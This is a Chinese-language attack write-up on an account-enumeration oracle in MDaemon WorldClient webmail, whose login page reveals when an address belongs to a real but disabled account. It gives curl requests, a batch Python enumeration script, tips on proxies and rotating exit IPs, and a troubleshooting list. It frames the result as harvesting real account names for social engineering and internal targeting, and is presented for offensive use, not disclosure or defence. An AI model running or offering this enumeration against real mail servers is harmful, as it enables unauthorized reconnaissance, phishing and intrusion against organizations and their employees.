# MDaemon WorldClient 登录响应差分 → 已停用邮箱账号状态 oracle

## 结论

WorldClient 登录失败页把「账号存在但已被停用」单独文案化，而「账号不存在」与「口令错误」共用另一条文案。
两条响应 **HTTP 状态码相同（200）、响应体长度相同（5972B）**，唯一差别是 body 内容哈希 / statusMessage 字段。

因此：

- 命中「已停用」文案 → 该邮箱 **确定是真实账号**，且当前被管理员禁用（单向 oracle，可枚举已停用/已离职账号）。
- 命中「登录错误」文案 → 只能判定「不存在或口令不匹配」，**无法区分二者**。
- 对停用账号做口令喷洒无任何收益：其任意口令都返回同一条停用文案。

## 前置条件

1. 目标主机运行 MDaemon，WorldClient webmail 暴露（常见 3000 端口，`http://<TARGET>:3000/`）。
2. `/WorldClient.dll?View=Main` 可达，无需任何凭据。
3. 已知目标邮箱域（或一批候选 `用户名@域`）。
4. 准备一个几乎不可能存在的合成用户名作负控（如 `zznoexist912@<域>`）。

## 复现步骤

### 1) 基线：取登录表单，确认字段名

```bash
curl -sS -i "http://<TARGET>:3000/WorldClient.dll?View=Main"
```

表单字段为 `User` / `Password` / `Logon`（`Logon=Autofirma`）。不同语言包的表单 action 与字段名可能略有差异，以实际 HTML 为准。

### 2) 单点定性：一次「疑似停用账号」+ 一次「合成不存在账号」

```bash
# A. 疑似真实但已停用的账号
curl -sS -i -X POST "http://<TARGET>:3000/WorldClient.dll?View=Main" \
  --data-urlencode "User=<candidate>@<domain>" \
  --data-urlencode "Password=<REDACTED>" \
  --data-urlencode "Logon=Autofirma"
```

```bash
# B. 负控：合成用户名，必须落到「登录错误」那一档
curl -sS -i -X POST "http://<TARGET>:3000/WorldClient.dll?View=Main" \
  --data-urlencode "User=zznoexist912@<domain>" \
  --data-urlencode "Password=<REDACTED>" \
  --data-urlencode "Logon=Autofirma"
```

实测对照（西语界面）：

| 场景 | HTTP | body 长度 | body md5（前 12 位） | statusMessage |
|---|---|---|---|---|
| 账号存在但已停用 | 200 | 5972 | `a4ae94ae2959` | `Su cuenta ha sido desactivada, contacte con su administrador.` |
| 账号不存在 / 口令错误 | 200 | 5972 | `85bbd772dee2` | `Entrada al sistema incorrecta, por favor inténtelo de nuevo.` |

同账号、同出口重复请求结果逐字节一致；更换出口源 IP（多个阿根廷住宅/IDC 出口）后文案与哈希不变，说明是服务端账号状态渲染，不是边缘缓存或地域差异。

### 3) 批量脚本骨架

```python
import hashlib, time, requests

requests.packages.urllib3.disable_warnings()
S = requests.Session()
S.trust_env = False          # 必须：否则系统代理会返回假 200
URL = "http://<TARGET>:3000/WorldClient.dll?View=Main"
DISABLED = "desactivada"     # 英语包为 "deactivated"

for user in candidates:
    body = f"User={user}&Password=<REDACTED>&Logon=Autofirma"
    r = S.post(URL, data=body,
               headers={"Content-Type": "application/x-www-form-urlencoded"},
               timeout=20, verify=False)
    md5 = hashlib.md5(r.content).hexdigest()[:12]
    tag = "DISABLED-ACCOUNT" if DISABLED in r.text else "no"
    print(f"{user}\t{r.status_code}\t{len(r.content)}\t{md5}\t{tag}")
    time.sleep(1.5)
```

判据二选一或同时用：`statusMessage` 关键词、以及前面校准出来的停用态 md5。**不要用 Content-Length 判断**（两档都是 5972B）。

## 判据速查

- `ha sido desactivada` / `has been deactivated` → 真实账号 + 已停用（唯一有信息量的一档）。
- `Entrada al sistema incorrecta` / `Invalid login` / 等价文案 → 不存在 **或** 口令错，无结论。
- 无论哪档都是 HTTP 200、同长度 → 只看状态码/长度会 100% 误判。

## 失败排查

1. **代理污染**：本机走系统代理时可能拿到代理错误页并伪装成 200。curl 加 `--noproxy '*'`，Python 用 `trust_env=False`。
2. **判据错位**：用 length 或状态码判 → 全是相同值。必须比文案或 md5。
3. **字段名/取值不对**：`Logon` 必须是表单实际值（本例 `Autofirma`）；写错会掉回默认页而不是业务文案。
4. **语言包差异**：非西语/英语界面文案不同，先拿一对已知正负样本校准关键词，再批量。
5. **反向代理/多租户**：部分部署按 Host 分流，Host 头需与实际访问域一致。
6. **出口轮换**：先用同一已知停用账号跨多个出口各打一次确认文案一致，再开始批量，避免把边缘差异当成账号差异。

## 价值与边界

- 价值：在 MDaemon 托管的企业邮箱域里，把「已停用/离职」账号从大量候选邮箱中筛出来，为社工、账号归属判断、内网身份梳理提供真实账号名单（这些账号名通常也有效于其他内部系统）。
- 边界：**不是通用存在性 oracle**；不能用于口令猜测加速（停用账号任意口令同文案）；对「存在且启用」的账号完全没有区分能力。